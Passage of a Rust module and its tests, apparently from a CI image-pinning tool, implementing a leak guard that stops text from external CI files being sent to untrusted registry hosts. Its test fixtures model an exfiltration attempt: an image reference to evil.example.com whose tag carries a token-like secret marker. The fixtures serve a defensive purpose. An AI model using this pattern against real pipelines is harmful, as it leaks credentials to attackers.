//! The leak guard (step 4b; VG6, D449, D450; §F.7): a group whose uses all
//! hold followed text is looked up only for a trusted destination or under
//! `send-followed-text`.

use std::ops::Range;

use super::{GroupPlan, UseState};
use crate::origin::{Composed, DefId, FileId, Part, Project, Site, Use};
use crate::plugin::{Plugin, ProjectFiles};
use crate::policy::Location;
use crate::policy::anyway::AnywayCase;
use crate::report::{ReasonClass, Skip};
use crate::run::Ctx;
pub(crate) use crate::share::Shown;
use crate::share::{self, TEXT_MAX, clip};

/// D446: the followed file of the first leaf of `c` read from one (a
/// literal whose site is on an external id), else `None`.
pub(super) fn followed(c: &Composed) -> Option<FileId> {
    fn first(parts: &[Part]) -> Option<FileId> {
        parts.iter().find_map(|part| match part {
            Part::Literal { at, .. } => at.file.is_external().then_some(at.file),
            Part::Var { parts, .. } => first(parts),
            Part::Computed { .. } => None,
        })
    }
    first(&c.parts)
}

/// D449, D566: whether `l`'s host is written in `c` by followed text: the
/// composed bytes of the first `/`-segment intersect a followed leaf, and
/// the segment is the location host in its normalised form
/// ([`Location::is_host`]: `:443` dropped, case folded) or, fail-safe,
/// has a host's shape where a host is written first (a `/` follows and the
/// segment holds `.`, `:` or an upper-case letter, or is `localhost`).
pub(super) fn host_followed(c: &Composed, l: &Location) -> bool {
    let mut spans = Vec::new();
    external_spans(&c.parts, None, &mut 0, &mut spans);
    let text = c.text();
    let end = text.find('/').unwrap_or(text.len());
    let seg = &text[..end];
    let shaped = end < text.len()
        && (seg.contains(['.', ':'])
            || seg.chars().any(|ch| ch.is_ascii_uppercase())
            || seg == "localhost");
    let names = !l.host.is_empty() && (shaped || l.is_host(seg));
    names && spans.iter().any(|(r, _)| r.start < end && r.start < r.end)
}

/// The definitions (`None`: none) whose followed text is in `tag`, the tag
/// `c` composes (`name:tag` or `name:tag@digest`). None for an untagged
/// value: its `latest` is written nowhere.
pub(super) fn followed_in_tag(c: &Composed, tag: &str) -> Vec<Option<DefId>> {
    let text = c.text();
    let end = text.rfind('@').unwrap_or(text.len());
    let name = text[..end].strip_suffix(tag);
    let Some(name) = name.filter(|name| name.ends_with(':')) else {
        return Vec::new();
    };
    let mut spans = Vec::new();
    external_spans(&c.parts, None, &mut 0, &mut spans);
    let within = |r: &Range<usize>| r.start < end && name.len() < r.end && r.start < r.end;
    spans.retain(|(r, _)| within(r));
    spans.into_iter().map(|(_, def)| def).collect()
}

/// D620, D637: `tag`, which `u` composes, holds followed text that no run may
/// write beside the pin: case D (V §5.9) is off for the definition it is read
/// from.
pub(super) fn withheld_tag<T>(ctx: &Ctx, project: &Project<T>, u: &Use<T>, tag: &str) -> bool {
    let case_d = |def: Option<DefId>| {
        let def = def.and_then(|d| share::def_of(project, d));
        def.is_some_and(|d| (ctx.policy()).anyway(AnywayCase::FollowedDefinition, &d.name))
    };
    let value = u.value.as_ref();
    value.is_ok_and(|c| !followed_in_tag(c, tag).into_iter().all(case_d))
}

/// The `text()` ranges of the leaves on external ids, in order, each with the
/// definition it is read from (innermost; `def` is the one around `parts`).
fn external_spans(
    parts: &[Part],
    def: Option<DefId>,
    off: &mut usize,
    out: &mut Vec<(Range<usize>, Option<DefId>)>,
) {
    for part in parts {
        match part {
            Part::Literal { at, text, .. } => {
                if at.file.is_external() {
                    out.push((*off..*off + text.len(), def));
                }
                *off += text.len();
            }
            Part::Computed { value, .. } => *off += value.len(),
            Part::Var { def, parts } => external_spans(parts, Some(*def), off, out),
        }
    }
}

/// Row 61's text (VD47, D449): followed text from `label` would reach
/// `host` (`host[:port]`, `an unknown host` or `a host named in <label>`).
fn guard_text(label: &str, host: &str) -> String {
    format!(
        "text from {label} would be sent to {host}, which is not a trusted registry \
         (leak guard; allow with trusted-registries, or send-followed-text to send anyway)"
    )
}

/// Step 4b (VG6, D450; §F.7): every group still to be looked up whose
/// representative holds followed text (the representative is its first
/// use without any, so then every use holds some, VD47) is looked up only
/// when its location (the one parse, VD63) is a trusted destination or
/// `send-followed-text` is on; an untrusted host sent to is recorded for
/// L5 (D448). Otherwise the group is skipped with row 61 (class `trust`).
/// A group already skipped keeps its reason.
pub(super) async fn check<P: Plugin>(
    _p: &P,
    ctx: &Ctx,
    project: &Project<P::Target>,
    states: &[UseState],
    _parsed: &[Option<P::Parsed>],
    mut groups: Vec<GroupPlan>,
    files: &dyn ProjectFiles,
) -> Vec<GroupPlan> {
    for g in &mut groups {
        let Some(rep) = g.rep else { continue };
        let Ok(c) = &project.uses[rep].value else {
            continue;
        };
        let Some(file) = followed(c) else { continue };
        let loc = states.get(rep).and_then(|s| s.location.as_ref());
        if sendable(ctx, loc).await {
            continue;
        }
        let label = files.file(file).map_or("", |f| f.display.as_str());
        let label = clip(label, TEXT_MAX);
        let host = match loc {
            None => "an unknown host".to_string(),
            Some(l) if host_followed(c, l) => format!("a host named in {label}"),
            Some(l) => l.port.map_or(l.host.clone(), |p| format!("{}:{p}", l.host)),
        };
        g.row = Some(Skip::new(ReasonClass::Trust, guard_text(&label, &host)));
        g.rep = None;
    }
    groups
}

/// VG6 (D448): whether followed text may go to `loc`: a trusted
/// destination (`pin.own` never makes one, S52), or any host under
/// `send-followed-text`, which records it for L5. No location: never.
async fn sendable(ctx: &Ctx, loc: Option<&Location>) -> bool {
    let Some(l) = loc else { return false };
    if ctx.trusted_destination(l).await {
        return true;
    }
    let on = ctx.send_followed_text();
    if on {
        ctx.record_followed_sent(&l.host);
    }
    on
}

/// D501 (S5, S12): whether a stale-pin lookup of `u` (D437, D438) at
/// `loc` may go out, by the group rule: never for a use sited in a
/// followed file (it gets no row either); for a value holding followed
/// text only where it may be sent ([`sendable`]); else always. A failed
/// use is judged by the composition it was seen or refused as (`seen()`,
/// T18b): fail closed.
pub(super) async fn may_look_up<T>(ctx: &Ctx, u: &Use<T>, loc: Option<&Location>) -> bool {
    !u.at.file.is_external() && (!holds_followed(u) || sendable(ctx, loc).await)
}

/// Whether the value of `u` may be compared with the tag it records before
/// [`may_look_up`] (its answer, no host recorded: nothing is sent yet).
/// Asking the trust may print a line, as a decision does (`--debug`), so it
/// comes first: else the run would tell whether the comment names followed
/// text (D637; security review 2 N4).
pub(super) async fn may_compare<T>(ctx: &Ctx, u: &Use<T>, loc: Option<&Location>) -> bool {
    if u.at.file.is_external() {
        return false;
    }
    let trusted = async |l| ctx.trusted_destination(l).await || ctx.send_followed_text();
    !holds_followed(u) || matches!(loc, Some(l) if trusted(l).await)
}

/// The value of `u`, or what a failed use was seen as, holds followed text.
fn holds_followed<T>(u: &Use<T>) -> bool {
    let c = match &u.value {
        Ok(c) => Some(c),
        Err(f) => f.seen(),
    };
    c.and_then(followed).is_some()
}

/// D502 (VD62, S7; §F.7): what any printer may show of use `u` (rows,
/// rule-1 and rule-4 reasons, notes, stale rows): a use sited in a
/// followed file shows `<label>:<line>` only; a composed text holding
/// followed text, in an output of a group not `looked_up`, shows the use
/// site as written; else the printer's own text.
pub(crate) fn shown<T>(u: &Use<T>, files: &dyn ProjectFiles, looked_up: bool) -> Shown {
    if u.at.file.is_external() {
        let label = files.file(u.at.file).map_or("", |f| f.display.as_str());
        return Shown::SiteOnly(format!("{label}:{}", u.at.line + 1));
    }
    let holds = u.value.as_ref().ok().and_then(followed).is_some();
    if looked_up || !holds {
        return Shown::Text;
    }
    Shown::AsWritten(written(&u.at, files).unwrap_or_default().to_string())
}

/// D502: the token of `at` as written (the bytes inside its quotes when
/// they are the value, else the whole token); `None` for a site in a
/// followed file, whose text no printer shows.
pub(crate) fn written<'a>(at: &Site, files: &'a dyn ProjectFiles) -> Option<&'a str> {
    if at.file.is_external() {
        return None;
    }
    let text = files.file(at.file)?.text.as_deref().ok()?;
    text.get(at.verbatim.clone().unwrap_or_else(|| at.span.clone()))
}

/// Followed projects for the tests of the guard, the stale-pin rule and
/// the printers (D501, D502): a run file and one followed file.
#[cfg(test)]
pub(super) mod support {
    use std::sync::Arc;

    use super::super::fake::{FakeModel, FakeTarget, Model, sel, var};
    use super::super::{GroupPlan, UseState, decide};
    use crate::files::{Followed, MemFiles};
    use crate::follow::External;
    use crate::origin::{FileId, Part, Project, Site};
    use crate::plugin::{Plugin, ProjectEnv, ProjectFiles};
    use crate::policy::{BaseSettings, Policy, RegistryPrefix, Trust};
    use crate::run::{Ctx, ResolverEnv, UpdatePolicy};

    /// The followed file's label.
    pub(crate) const LABEL: &str = "teama/ci-lib:vars.yml";
    /// The marker no output of a group not looked up may hold (§G.1b).
    pub(crate) const MARKER: &str = "glpat-secret::";

    /// `base` plus one followed file `LABEL` holding `text`, and its id.
    pub(crate) fn with_followed<'a>(base: &'a MemFiles, text: &str) -> (Followed<'a>, FileId) {
        let mut f = Followed::new(base);
        let e = External::Project {
            host: "gitlab.example.com".into(),
            project: "teama/ci-lib".into(),
            git_ref: None,
            file: "vars.yml".into(),
        };
        let id = f.insert(e, false, LABEL, Ok(Arc::from(text)));
        (f, id)
    }

    /// The site of the first `token` in file `id` (quotes stripped from
    /// the value).
    pub(crate) fn site_in(files: &dyn ProjectFiles, id: FileId, token: &str) -> Site {
        let text = files.file(id).expect("a known file").text.as_deref();
        let text = text.expect("a readable file");
        let start = text.find(token).expect("the token");
        let line = text[..start].matches('\n').count();
        let value = token.trim_matches(['"', '\'']);
        Site::new(id, text, line, start..start + token.len(), value, true)
    }

    /// The bytes `start..start + text.len()` of `at`'s value as a literal.
    pub(crate) fn sub(at: &Site, start: usize, text: &str) -> Part {
        Part::Literal {
            at: at.clone(),
            range: start..start + text.len(),
            text: text.to_string(),
        }
    }

    /// The run file of [`exfil`]: one use reading followed `T`.
    pub(crate) const EXFIL: &str = "j:\n  image: evil.example.com/x:$T-1\n";
    /// The followed file of [`exfil`].
    pub(crate) const VARS: &str =
        "T: \"glpat-secret::\"\nH: evil.example.com\nIMG: evil.example.com/y:2\n";

    /// S28's shape: `image: evil.example.com/x:$T-1` in `ci.yml`, `T`
    /// defined in the followed file `ext`.
    pub(crate) fn exfil(files: &dyn ProjectFiles, ext: FileId) -> Project<FakeTarget> {
        let mut m = Model::over(files);
        let at = m.site("ci.yml", "evil.example.com/x:$T-1");
        let def_at = site_in(files, ext, "\"glpat-secret::\"");
        let t_lit = m.lit(&def_at);
        let t = m.def("T", def_at, "global");
        let parts = vec![
            sub(&at, 0, "evil.example.com/x:"),
            var(t, vec![t_lit]),
            sub(&at, 21, "-1"),
        ];
        m.use_ok("image", at, "j", parts);
        m.build()
    }

    /// A context whose policy trusts `trusted` registries, owns `own`
    /// ones and has `send-followed-text` = `send`.
    pub(crate) fn ctx(trusted: &[&str], own: &[&str], send: bool) -> Ctx {
        let entries = |e: &[&str]| -> Vec<RegistryPrefix> {
            let parse = |s: &&str| RegistryPrefix::parse_entry(s).expect("an entry");
            e.iter().map(parse).collect()
        };
        let trust = Trust {
            registries: entries(trusted),
            own_extra: entries(own),
            ..Trust::default()
        };
        let base = BaseSettings {
            style: crate::policy::Style::Digest,
            update: UpdatePolicy::for_tests(),
        };
        let policy = Policy::new(base, vec![], Arc::new(trust)).with_send_followed_text(send);
        Ctx::new(UpdatePolicy::for_tests(), 0, ResolverEnv::default()).with_policy(policy)
    }

    /// Steps 3–4b over `fake`'s model: the model, the states (as `edit`
    /// leaves them after step 3) and the guarded groups.
    pub(crate) async fn guarded(
        fake: &FakeModel,
        ctx: &Ctx,
        files: &dyn ProjectFiles,
        edit: impl FnOnce(&mut Vec<UseState>),
    ) -> (Project<FakeTarget>, Vec<UseState>, Vec<GroupPlan>) {
        let (env, sel) = (ProjectEnv::default(), sel());
        let project = fake.project(files, &env, &sel).expect("a model");
        let (mut states, parsed) = decide::uses(fake, ctx, &project, &env, &sel, files).await;
        edit(&mut states);
        let groups = decide::check(&project, &states, files);
        let groups = super::check(fake, ctx, &project, &states, &parsed, groups, files).await;
        (project, states, groups)
    }
}

#[cfg(test)]
mod tests {
    use super::super::fake::{FakeModel, FakeTarget};
    use super::support::*;
    use super::*;
    use crate::files::MemFiles;
    use crate::origin::{DefId, Part, Site};
    use crate::policy::LocationKind;

    const EXT: u32 = FileId::EXTERNAL_BASE;

    /// A literal of `text` read from file `file`.
    fn lit(file: u32, text: &str) -> Part {
        let at = Site {
            file: FileId(file),
            line: 0,
            span: 0..text.len(),
            verbatim: Some(0..text.len()),
            comment_ok: true,
        };
        Part::Literal {
            at,
            range: 0..text.len(),
            text: text.to_string(),
        }
    }

    fn var(def: u32, parts: Vec<Part>) -> Part {
        Part::Var {
            def: DefId(def),
            parts,
        }
    }

    fn composed(parts: Vec<Part>) -> Composed {
        Composed { parts }
    }

    fn registry(host: &str, port: Option<u16>) -> Location {
        Location {
            host: host.to_string(),
            port,
            path: "x".to_string(),
            kind: LocationKind::Registry,
        }
    }

    /// D446: run-file literals and computed parts are no followed text.
    #[test]
    fn followed_none_for_run_text() {
        let computed = Part::Computed {
            name: "CI_X".into(),
            value: "v".into(),
        };
        let c = composed(vec![
            lit(0, "reg/app:"),
            var(0, vec![lit(3, "1")]),
            computed,
        ]);
        assert_eq!(followed(&c), None);
        assert_eq!(followed(&Composed::default()), None);
    }

    /// D446: the first leaf on an external id, depth first, through
    /// definitions.
    #[test]
    fn followed_first_external_leaf() {
        let inner = var(1, vec![lit(EXT + 1, "a"), lit(EXT, "b")]);
        let c = composed(vec![lit(0, "reg/app:"), var(0, vec![inner]), lit(EXT, "c")]);
        assert_eq!(followed(&c), Some(FileId(EXT + 1)));
        let direct = composed(vec![lit(EXT + 4, "evil.example.com/x:1")]);
        assert_eq!(followed(&direct), Some(FileId(EXT + 4)));
    }

    /// D637 (security review 2 N5): only followed bytes of the tag count, each
    /// with its innermost definition.
    #[test]
    fn followed_in_tag_table() {
        let ext = |text: &str| var(1, vec![lit(EXT, text)]);
        let run = |text: &str| lit(0, text);
        let nested = var(0, vec![ext("1")]);
        let table: [(&str, Vec<Part>, &str, usize); 8] = [
            ("the tag", vec![run("r/x:"), ext("1")], "1", 1),
            ("through a run variable", vec![run("r/x:"), nested], "1", 1),
            (
                "a part of it",
                vec![run("r/x:1"), ext("-a"), run("@d")],
                "1-a",
                1,
            ),
            ("the whole value", vec![ext("r:5/x:1")], "1", 1),
            ("the registry", vec![ext("r"), run("/x:1@d")], "1", 0),
            ("up to the colon", vec![ext("r/x:"), run("1")], "1", 0),
            ("the digest", vec![run("r/x:1@"), ext("d")], "1", 0),
            ("no tag", vec![ext("r/latest"), run("@d")], "latest", 0),
        ];
        for (name, parts, tag, n) in table {
            let got = followed_in_tag(&composed(parts), tag);
            assert_eq!(got, vec![Some(DefId(1)); n], "{name}");
        }
    }

    /// D449: only a host written by followed bytes in the first segment
    /// counts; a followed tag, the default host or a run-file host do not.
    #[test]
    fn host_followed_only_for_host_segment() {
        let evil = registry("evil.example.com", None);
        // `$H/x:1` with `H` followed.
        let h = composed(vec![
            var(0, vec![lit(EXT, "evil.example.com")]),
            lit(0, "/x:1"),
        ]);
        assert!(host_followed(&h, &evil));
        // `evil.$D/x:1` with `D` followed: the segment intersects it.
        let part = composed(vec![lit(0, "evil."), var(0, vec![lit(EXT, "example.com")])]);
        let part = composed([part.parts, vec![lit(0, "/x:1")]].concat());
        assert!(host_followed(&part, &evil));
        // ASCII case-insensitive, port included.
        let upper = composed(vec![lit(EXT, "EVIL.example.com:5000/x:1")]);
        assert!(host_followed(
            &upper,
            &registry("evil.example.com", Some(5000))
        ));
        // `evil.example.com/x:$T` with `T` followed: the tag only.
        let tag = composed(vec![
            lit(0, "evil.example.com/x:"),
            var(0, vec![lit(EXT, "1")]),
        ]);
        assert!(!host_followed(&tag, &evil));
        // A followed `library/x` goes to the default host, not written.
        let lib = composed(vec![lit(EXT, "library/x:1")]);
        assert!(!host_followed(&lib, &registry("docker.io", None)));
        // No followed text at all.
        let run = composed(vec![lit(0, "evil.example.com/x:1")]);
        assert!(!host_followed(&run, &evil));
    }

    /// D449 (review L3, D553): the segment equals the location host and
    /// port; a segment that merely holds the host does not name it.
    #[test]
    fn host_followed_equals_not_contains() {
        let evil = registry("evil.example.com", Some(5000));
        let equal = composed(vec![lit(EXT, "Evil.Example.com:5000/x:1")]);
        assert!(host_followed(&equal, &evil));
        // D566: a host-shaped first segment is value-free even when it is
        // not the location host (fail-safe; D553's equality alone leaked).
        let longer = composed(vec![lit(EXT, "registry.evil.example.com:5000/x:1")]);
        assert!(host_followed(&longer, &evil));
        // A namespace on the default host is not the host.
        let ns = composed(vec![lit(EXT, "team/x:1")]);
        assert!(!host_followed(&ns, &registry("docker.io", None)));
    }

    /// D566 (final review H1): the segment is compared in the location's
    /// normalised form: `:443` / `:0443` dropped, case folded; another
    /// port is kept. A single-label GitLab host is matched by that form.
    #[test]
    fn host_followed_normalised_form() {
        let secret = registry("glpat-secret.example.com", None);
        for seg in [
            "glpat-secret.example.com:443",
            "glpat-secret.example.com:0443",
            "GLPAT-SECRET.example.com:443",
        ] {
            assert!(secret.is_host(seg), "{seg}");
            let c = composed(vec![lit(EXT, &format!("{seg}/x:1"))]);
            assert!(host_followed(&c, &secret), "{seg}");
        }
        assert!(!secret.is_host("glpat-secret.example.com:5000"));
        assert!(registry("h.example.com", Some(5000)).is_host("H.example.com:5000"));
        let gl = Location::project("myhost:443", "g/p");
        assert!(gl.is_host("MyHost"));
        let c = composed(vec![lit(EXT, "myhost:443/g/p/c@1")]);
        assert!(host_followed(&c, &gl));
        let single = composed(vec![lit(EXT, "myhost/g/p/c@1")]);
        assert!(host_followed(&single, &gl));
    }

    /// Row 61's text for `label` and `host`.
    fn row61(host: &str) -> Skip {
        let text = format!(
            "text from {LABEL} would be sent to {host}, which is not a trusted registry \
             (leak guard; allow with trusted-registries, or send-followed-text to send anyway)"
        );
        Skip::new(ReasonClass::Trust, text)
    }

    /// S28, row 61 (VG6, D450): a group whose uses all hold followed text
    /// is skipped for an untrusted host: no representative, class `trust`.
    #[tokio::test]
    async fn guard_skips_untrusted() {
        let base = MemFiles::new().run("ci.yml", EXFIL);
        let (files, ext) = with_followed(&base, VARS);
        let fake = FakeModel::new(vec![exfil(&files, ext)]);
        let ctx = ctx(&[], &[], false);
        let (_, _, groups) = guarded(&fake, &ctx, &files, |_| {}).await;
        assert_eq!(
            (groups[0].row.clone(), groups[0].rep),
            (Some(row61("evil.example.com")), None)
        );
        assert!(ctx.followed_sent().is_empty());
        assert!(!groups[0].row.as_ref().unwrap().text.contains(MARKER));
    }

    /// S29, row 62: a trusted destination is looked up; nothing recorded.
    #[tokio::test]
    async fn guard_trusted_looks_up() {
        let base = MemFiles::new().run("ci.yml", EXFIL);
        let (files, ext) = with_followed(&base, VARS);
        let fake = FakeModel::new(vec![exfil(&files, ext)]);
        let ctx = ctx(&["evil.example.com"], &[], false);
        let (_, _, groups) = guarded(&fake, &ctx, &files, |_| {}).await;
        assert_eq!((groups[0].row.clone(), groups[0].rep), (None, Some(0)));
        assert!(ctx.followed_sent().is_empty());
    }

    /// S30, row 62 (D448): under `send-followed-text` the untrusted host is
    /// looked up and recorded for L5.
    #[tokio::test]
    async fn guard_opt_in_records_host() {
        let base = MemFiles::new().run("ci.yml", EXFIL);
        let (files, ext) = with_followed(&base, VARS);
        let fake = FakeModel::new(vec![exfil(&files, ext)]);
        let ctx = ctx(&[], &[], true);
        let (_, _, groups) = guarded(&fake, &ctx, &files, |_| {}).await;
        assert_eq!((groups[0].row.clone(), groups[0].rep), (None, Some(0)));
        assert_eq!(ctx.followed_sent(), ["evil.example.com"]);
    }

    /// Row 61: no location is an unknown host, never sent (also under
    /// `send-followed-text`).
    #[tokio::test]
    async fn guard_unknown_host() {
        let base = MemFiles::new().run("ci.yml", EXFIL);
        let (files, ext) = with_followed(&base, VARS);
        let fake = FakeModel::new(vec![exfil(&files, ext)]);
        let ctx = ctx(&[], &[], true);
        let (_, _, groups) = guarded(&fake, &ctx, &files, |s| s[0].location = None).await;
        assert_eq!(
            (groups[0].row.clone(), groups[0].rep),
            (Some(row61("an unknown host")), None)
        );
        assert!(ctx.followed_sent().is_empty());
    }

    /// D449: a host the followed file wrote is not printed.
    #[tokio::test]
    async fn guard_host_named_in_label() {
        let base = MemFiles::new().run("ci.yml", "j:\n  image: $H/x:1\n");
        let (files, ext) = with_followed(&base, VARS);
        let mut m = super::super::fake::Model::over(&files);
        let at = m.site("ci.yml", "$H/x:1");
        let def_at = site_in(&files, ext, "evil.example.com");
        let lit = m.lit(&def_at);
        let h = m.def("H", def_at, "global");
        let parts = vec![super::super::fake::var(h, vec![lit]), sub(&at, 2, "/x:1")];
        m.use_ok("image", at, "j", parts);
        let fake = FakeModel::new(vec![m.build()]);
        let ctx = ctx(&[], &[], false);
        let (_, _, groups) = guarded(&fake, &ctx, &files, |_| {}).await;
        let named = format!("a host named in {LABEL}");
        assert_eq!(
            (groups[0].row.clone(), groups[0].rep),
            (Some(row61(&named)), None)
        );
    }

    /// VD47, D450 (review M1): a group with a use without followed text is
    /// resolved through that use, the first one by (file, line), not the
    /// first use.
    #[tokio::test]
    async fn guard_mixed_group_uses_run_text() {
        let run = "variables:\n  TAG: \"1\"\na:\n  image: $REG/app:$TAG\nb:\n  image: reg.example.com/app:$TAG\n";
        let base = MemFiles::new().run("ci.yml", run);
        let (files, ext) = with_followed(&base, "REG: reg.example.com\n");
        let mut m = super::super::fake::Model::over(&files);
        let tag_at = m.site("ci.yml", "\"1\"");
        let tag_lit = m.lit(&tag_at);
        let tag = m.def("TAG", tag_at, "global");
        let reg_at = site_in(&files, ext, "reg.example.com");
        let reg_lit = m.lit(&reg_at);
        let reg = m.def("REG", reg_at, "global");
        let var = super::super::fake::var;
        let a = m.site("ci.yml", "$REG/app:$TAG");
        let a_parts = vec![
            var(reg, vec![reg_lit]),
            sub(&a, 4, "/app:"),
            var(tag, vec![tag_lit.clone()]),
        ];
        m.use_ok("image", a, "a", a_parts);
        let b = m.site("ci.yml", "reg.example.com/app:$TAG");
        let b_parts = vec![sub(&b, 0, "reg.example.com/app:"), var(tag, vec![tag_lit])];
        m.use_ok("image", b, "b", b_parts);
        let fake = FakeModel::new(vec![m.build()]);
        let ctx = ctx(&[], &[], false);
        let (_, _, groups) = guarded(&fake, &ctx, &files, |_| {}).await;
        assert_eq!(groups.len(), 1);
        assert_eq!((groups[0].row.clone(), groups[0].rep), (None, Some(1)));
        assert!(ctx.followed_sent().is_empty());
    }

    /// S52, row 71 (PT-C20): `pin.own` makes a destination own, never
    /// trusted.
    #[tokio::test]
    async fn guard_pin_own_not_trusted() {
        let base = MemFiles::new().run("ci.yml", EXFIL);
        let (files, ext) = with_followed(&base, VARS);
        let fake = FakeModel::new(vec![exfil(&files, ext)]);
        let ctx = ctx(&[], &["evil.example.com"], false);
        let (_, _, groups) = guarded(&fake, &ctx, &files, |_| {}).await;
        assert_eq!(
            (groups[0].row.clone(), groups[0].rep),
            (Some(row61("evil.example.com")), None)
        );
    }

    /// guard (D450, "guard after every other skip"): a group already
    /// skipped keeps its reason.
    #[tokio::test]
    async fn guard_after_other_skips() {
        let base = MemFiles::new().run("ci.yml", EXFIL);
        let (files, ext) = with_followed(&base, VARS);
        let refused = Skip::new(ReasonClass::UnknownValue, "refused");
        let fake = FakeModel::new(vec![exfil(&files, ext)]).parse_err(0, refused.clone());
        let ctx = ctx(&[], &[], false);
        let (_, _, groups) = guarded(&fake, &ctx, &files, |_| {}).await;
        assert_eq!(
            (groups[0].row.clone(), groups[0].rep),
            (Some(refused), None)
        );
    }

    /// D502: step 3 records, per use, what the reasons may show: the use
    /// site as written for followed text, `<label>:<line>` for a use in a
    /// followed file; a looked-up use shows its own text.
    #[tokio::test]
    async fn uses_record_shown() {
        let base = MemFiles::new().run("ci.yml", EXFIL);
        let (files, ext) = with_followed(&base, VARS);
        let mut p = exfil(&files, ext);
        let mut m = super::super::fake::Model::over(&files);
        let img = site_in(&files, ext, "evil.example.com/y:2");
        m.use_ok("image", img.clone(), "k", vec![m.lit(&img)]);
        p.uses.extend(m.build().uses);
        let fake = FakeModel::new(vec![p]);
        let (p, states, _) = guarded(&fake, &ctx(&[], &[], false), &files, |_| {}).await;
        let written = "evil.example.com/x:$T-1".to_string();
        assert_eq!(states[0].seen.shown, Shown::AsWritten(written));
        assert_eq!(states[1].seen.shown, Shown::SiteOnly(format!("{LABEL}:3")));
        assert_eq!(shown(&p.uses[0], &files, true), Shown::Text);
        assert_eq!(super::written(&p.uses[1].at, &files), None);
    }

    /// Guard (D502): uses of run text show BA's texts everywhere, with a
    /// followed file present, looked up or not.
    #[tokio::test]
    async fn printers_run_text_unchanged() {
        let run = "j:\n  image: evil.example.com/x:1\n";
        let base = MemFiles::new().run("ci.yml", run);
        let (files, _) = with_followed(&base, VARS);
        let mut m = super::super::fake::Model::over(&files);
        let at = m.site("ci.yml", "evil.example.com/x:1");
        m.use_ok("image", at.clone(), "j", vec![m.lit(&at)]);
        let fake = FakeModel::new(vec![m.build()]);
        let (p, states, groups) = guarded(&fake, &ctx(&[], &[], false), &files, |_| {}).await;
        assert_eq!((groups[0].row.clone(), groups[0].rep), (None, Some(0)));
        assert_eq!(states[0].seen.shown, Shown::Text);
        for looked_up in [false, true] {
            assert_eq!(shown(&p.uses[0], &files, looked_up), Shown::Text);
        }
        assert_eq!(super::written(&at, &files), Some("evil.example.com/x:1"));
    }

    /// [`exfil`]'s files plus `IMG` (followed) read by two jobs, and a
    /// literal of run text.
    const MIXED: &str = "a:\n  image: a.example.com/x:1\nb:\n  image: $IMG\nc:\n  image: $IMG\n";

    fn mixed(files: &dyn ProjectFiles, ext: FileId) -> Project<FakeTarget> {
        let mut m = super::super::fake::Model::over(files);
        let at = m.site("ci.yml", "a.example.com/x:1");
        m.use_ok("image", at.clone(), "a", vec![m.lit(&at)]);
        let def_at = site_in(files, ext, "evil.example.com/y:2");
        let lit = m.lit(&def_at);
        let img = m.def("IMG", def_at, "global");
        for (n, job) in ["b", "c"].into_iter().enumerate() {
            let at = m.site_nth("ci.yml", "$IMG", n);
            m.use_ok(
                "image",
                at,
                job,
                vec![super::super::fake::var(img, vec![lit.clone()])],
            );
        }
        m.build()
    }

    const SHARED: &str =
        "variables:\n  IMG: reg.example.com/app:1\nj:\n  image: $IMG\nk:\n  image: $IMG\n";

    fn shared(files: &dyn ProjectFiles, _: FileId) -> Project<FakeTarget> {
        let mut m = super::super::fake::Model::over(files);
        let def_at = m.site("ci.yml", "reg.example.com/app:1");
        let lit = m.lit(&def_at);
        let img = m.def("IMG", def_at, "global");
        for (n, job) in ["j", "k"].into_iter().enumerate() {
            let at = m.site_nth("ci.yml", "$IMG", n);
            m.use_ok(
                "image",
                at,
                job,
                vec![super::super::fake::var(img, vec![lit.clone()])],
            );
        }
        m.build()
    }

    type Build = fn(&dyn ProjectFiles, FileId) -> Project<FakeTarget>;

    /// VD63, S4 (property over fake projects and policies): the whole pass
    /// parses each use once, and every request goes to the host of the
    /// location of that one parse (the composed text's).
    #[tokio::test]
    async fn request_host_is_location_host() {
        use super::super::fake::{location_of, sel};
        use super::super::{PassIn, over};
        use crate::plugin::ProjectEnv;
        use std::sync::atomic::Ordering::SeqCst;
        use tokio::sync::Semaphore;
        let cases: [(&str, Build); 3] = [(EXFIL, exfil), (MIXED, mixed), (SHARED, shared)];
        let policies: [(&[&str], bool); 3] =
            [(&[], false), (&["evil.example.com"], false), (&[], true)];
        let mut requests = 0;
        for (run, build) in cases {
            for (trusted, send) in policies {
                let base = MemFiles::new().run("ci.yml", run);
                let (files, ext) = with_followed(&base, VARS);
                let project = build(&files, ext);
                let fake = FakeModel::new(vec![project.clone()]);
                let (env, sel) = (ProjectEnv::default(), sel());
                let i = PassIn {
                    files: &base,
                    env: &env,
                    sel: &sel,
                    concurrency: 4,
                };
                let phase = async |_: &Semaphore| with_followed(&base, VARS).0;
                over(&fake, &ctx(trusted, &[], send), i, phase)
                    .await
                    .expect("a pass");
                let ok = project.uses.iter().filter(|u| u.value.is_ok()).count();
                let case = format!("{run:?} {trusted:?} {send}");
                assert_eq!(fake.calls.parse_use.load(SeqCst), ok, "{case}");
                for (index, _, loc) in fake.asked.lock().unwrap().iter() {
                    let c = project.uses[*index].value.as_ref().expect("a composed use");
                    assert_eq!(loc.host, location_of(&c.text()).host, "{case}");
                    requests += 1;
                }
            }
        }
        assert!(requests >= 6, "the property holds no request: {requests}");
    }

    /// D503 (row 45b; review H3): with `outside-run-match = "TAG"`, a
    /// group whose `TAG` is defined in a followed file stays skipped
    /// (`outside`, read only): case C never dissolves or pins it. Control:
    /// the same definition in a context file is taken by case C.
    #[tokio::test]
    async fn followed_definition_not_case_c() {
        use crate::policy::anyway::{AnywayCase, AnywaySettings};
        use crate::policy::{BaseSettings, Policy, Trust};
        use crate::run::{ResolverEnv, UpdatePolicy};
        let mut spec = [(false, ""); 5];
        spec[AnywayCase::OutsideRun as usize] = (false, "TAG");
        let base = BaseSettings {
            style: crate::policy::Style::Digest,
            update: UpdatePolicy::for_tests(),
        };
        let anyway = AnywaySettings::new(spec).expect("valid settings");
        let policy = Policy::new(base, vec![], std::sync::Arc::new(Trust::default()));
        let ctx = Ctx::new(UpdatePolicy::for_tests(), 0, ResolverEnv::default())
            .with_policy(policy.with_anyway(anyway));
        let run = "j:\n  image: reg.example.com/app:$TAG\n";
        let base = MemFiles::new()
            .run("ci.yml", run)
            .repo("ctx.yml", "TAG: \"1.0\"\n");
        let (files, ext) = with_followed(&base, "TAG: \"1.0\"\n");
        for followed in [true, false] {
            let mut m = super::super::fake::Model::over(&files);
            let at = m.site("ci.yml", "reg.example.com/app:$TAG");
            let def_at = match followed {
                true => site_in(&files, ext, "\"1.0\""),
                false => m.site("ctx.yml", "\"1.0\""),
            };
            let lit = m.lit(&def_at);
            let tag = m.def("TAG", def_at, "global");
            let parts = vec![
                sub(&at, 0, "reg.example.com/app:"),
